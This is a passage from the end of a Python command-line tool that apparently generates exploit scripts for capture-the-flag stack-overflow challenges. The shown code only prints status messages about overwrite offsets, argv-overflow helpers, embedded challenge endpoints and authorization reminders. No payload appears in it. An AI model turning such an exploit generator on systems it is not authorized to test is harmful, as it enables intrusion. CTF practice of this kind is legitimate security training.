                    print("This local-only helper supplies an argv[1] overflow to the explicit signal handler; it is not a TCP exploit.")
                else:
                    print("The input was generated by bounded local symbolic execution.")
            else:
                print(f"Detected stack overwrite candidate: offset={offset}, {symbol}={address:#x}")
                if symbol.startswith("stack-value overwrite"):
                    print("Verify the compare, branch, and input protocol in objdump/GDB before using the candidate.")
            if endpoint:
                print(f"Embedded CTF endpoint: {endpoint[0]}:{endpoint[1]}")
                print("Run the generated script only for the challenge instance you are authorized to solve.")
            elif symbol.startswith("argv overflow"):
                print("Local process-argument helper only; no HOST PORT interface is generated.")
            else:
                print("No endpoint embedded; run locally, or pass HOST PORT to the generated script.")
            print("Check that the supplied source/build matches the remote challenge before using it.")
        elif args.command == "tools":
            show_tools()
        else:
            return tui()
    except (ValueError, RuntimeError, OSError) as exc:
        print(f"error: {exc}", file=sys.stderr)
        return 2
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
